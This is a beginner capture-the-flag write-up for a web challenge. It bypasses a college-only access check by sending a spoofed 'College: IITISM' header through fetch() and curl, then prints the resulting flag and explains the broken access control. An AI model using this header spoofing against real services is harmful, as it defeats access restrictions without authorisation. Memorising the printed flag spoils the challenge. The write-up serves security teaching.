# Level 0x7 – Where you HEADED at?

**Category:** Web
**Vulnerability:** Broken Access Control – HTTP Header Manipulation
**Difficulty:** Beginner

## Overview

The challenge checks whether the visitor belongs to IIT (ISM) Dhanbad. The page displays the message:

> This is a very secure website, available only to those who have their college as IITISM.

## Approach

1. Open the challenge website.
2. The page displays the current User-Agent. Changing it to `IITISM` alone does not reveal the flag.
3. Open Chrome DevTools → Network and inspect the HTTP request.
4. Identify that the application expects a custom HTTP request header named `College`.

## Finding the Flag

Paste the following in console,

```http
fetch(location.href, {
  headers: {
    "College": "IITISM"
  }
}).then(r => r.text()).then(console.log);
```

Alternatively, use the terminal:

```bash
curl -i -H "College: IITISM" http://51.20.129.205/
```

- `-i` displays HTTP response headers along with the response body.
- `-H` adds a custom HTTP request header.

The server responds with the flag in the HTML:

```text
oswap{d12f30eded40bd2cb755ea94fe4f12cf}
```

## Vulnerability Explanation

The application relies on a client-controlled HTTP request header (`College`) to determine whether a visitor belongs to IITISM.

HTTP headers can be modified by the client. Anyone can therefore send `College: IITISM`, regardless of their actual college.

The application incorrectly trusts this user-supplied header as proof of identity or affiliation, allowing visitors to bypass the intended access restriction.

## Flag

```text
oswap{d12f30eded40bd2cb755ea94fe4f12cf}
```

## Key Takeaways

- HTTP requests contain headers that provide additional information to servers.
- The User-Agent and custom HTTP headers serve different purposes.
- Custom HTTP headers can be modified by clients.
- Client-controlled headers should never be trusted as proof of identity or authorization.
- Access control must be enforced through proper server-side authorization checks.
